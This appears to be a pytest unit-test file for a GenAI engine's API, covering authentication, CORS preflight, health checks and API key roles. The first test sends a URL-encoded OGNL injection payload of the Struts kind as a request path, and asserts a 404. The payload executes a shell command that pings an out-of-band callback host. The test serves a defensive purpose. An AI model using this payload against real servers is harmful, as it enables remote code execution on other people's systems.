import pytest

from tests.clients.base_test_client import (
    MASTER_KEY_AUTHORIZED_HEADERS,
    GenaiEngineTestClientBase,
)
from utils import constants


@pytest.mark.unit_tests
def test_file_path_too_long(client: GenaiEngineTestClientBase):
    path = "%25%7B%28%23dm%3D%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS%29.%28%23_memberAccess%3F%28%23_memberAccess%3D%23dm%29%3A%28%28%23container%3D%23context%5B%27com.opensymphony.xwork2.ActionContext.container%27%5D%29.%28%23ognlUtil%3D%23container.getInstance%28%40com.opensymphony.xwork2.ognl.OgnlUtil%40class%29%29.%28%23ognlUtil.getExcludedPackageNames%28%29.clear%28%29%29.%28%23ognlUtil.getExcludedClasses%28%29.clear%28%29%29.%28%23context.setMemberAccess%28%23dm%29%29%29%29.%28%23cmd%3D%27ping%20ar5i7w09vwgei12n49gwe13k2b81wq.oastify.com%20-c1%27%29.%28%23iswin%3D%28%40java.lang.System%40getProperty%28%27os.name%27%29.toLowerCase%28%29.contains%28%27win%27%29%29%29.%28%23cmds%3D%28%23iswin%3F%7B%27cmd.exe%27%2C%27/c%27%2C%23cmd%7D%3A%7B%27/bin/bash%27%2C%27-c%27%2C%23cmd%7D%29%29.%28%23p%3Dnew%20java.lang.ProcessBuilder%28%23cmds%29%29.%28%23p.redirectErrorStream%28true%29%29.%28%23process%3D%23p.start%28%29%29.%28%40org.apache.commons.io.IOUtils%40toString%28%23process.getInputStream%28%29%29%29%7D"
    assert (
        client.base_client.get(
            path,
            headers=client.authorized_user_api_key_headers,
        ).status_code
        == 404
    )


@pytest.mark.unit_tests
def test_muti_auth_methods_unit_test(client: GenaiEngineTestClientBase):
    path = "api/v2/tasks"
    for expected_status_code, kwargs in [
        (200, {"headers": client.authorized_user_api_key_headers}),
        (200, {"headers": MASTER_KEY_AUTHORIZED_HEADERS}),
        (
            401,
            {
                "headers": {
                    "Authorization": "Bearer this_doesnt_match_any_api_key",
                },
            },
        ),
        # A key is only read from the Authorization header, never from a cookie.
        (
            401,
            {
                "cookies": {
                    "ACCESS_TOKEN": client.authorized_user_api_key_headers[
                        "Authorization"
                    ],
                },
            },
        ),
    ]:
        response = client.base_client.get(path, **kwargs)
        assert response.status_code == expected_status_code
        assert "full_stacktrace" not in response.headers
        client.base_client.cookies.clear()


@pytest.mark.unit_tests
def test_unathenticated_options_request_allowed(client: GenaiEngineTestClientBase):
    headers = {}
    headers["Origin"] = "http://localhost"
    headers["Access-Control-Request-Method"] = "GET"
    response = client.base_client.options("/inferences/query", headers=headers)
    assert response.status_code == 200


@pytest.mark.unit_tests
def test_unathenticated_health_request_allowed(client: GenaiEngineTestClientBase):
    response = client.base_client.get("/health")
    assert response.status_code == 200


@pytest.mark.unit_tests
@pytest.mark.parametrize(
    "given_description, given_role",
    [
        ("Some random description", [constants.TASK_ADMIN]),
        ("Some random description", [constants.VALIDATION_USER]),
    ],
)
def test_create_api_key_with_role(
    given_description: str,
    given_role: str,
    client: GenaiEngineTestClientBase,
):
    status_code, response = client.create_api_key(
        description=given_description,
        roles=given_role,
    )
    assert status_code == 200
    assert response.description == given_description

    client.deactivate_api_key(response)


@pytest.mark.unit_tests
def test_create_api_key_with_invalid_role(client: GenaiEngineTestClientBase):
    status_code, _ = client.create_api_key(
        description="Not valid role",
        roles=["invalid_role"],
    )
    assert status_code == 400
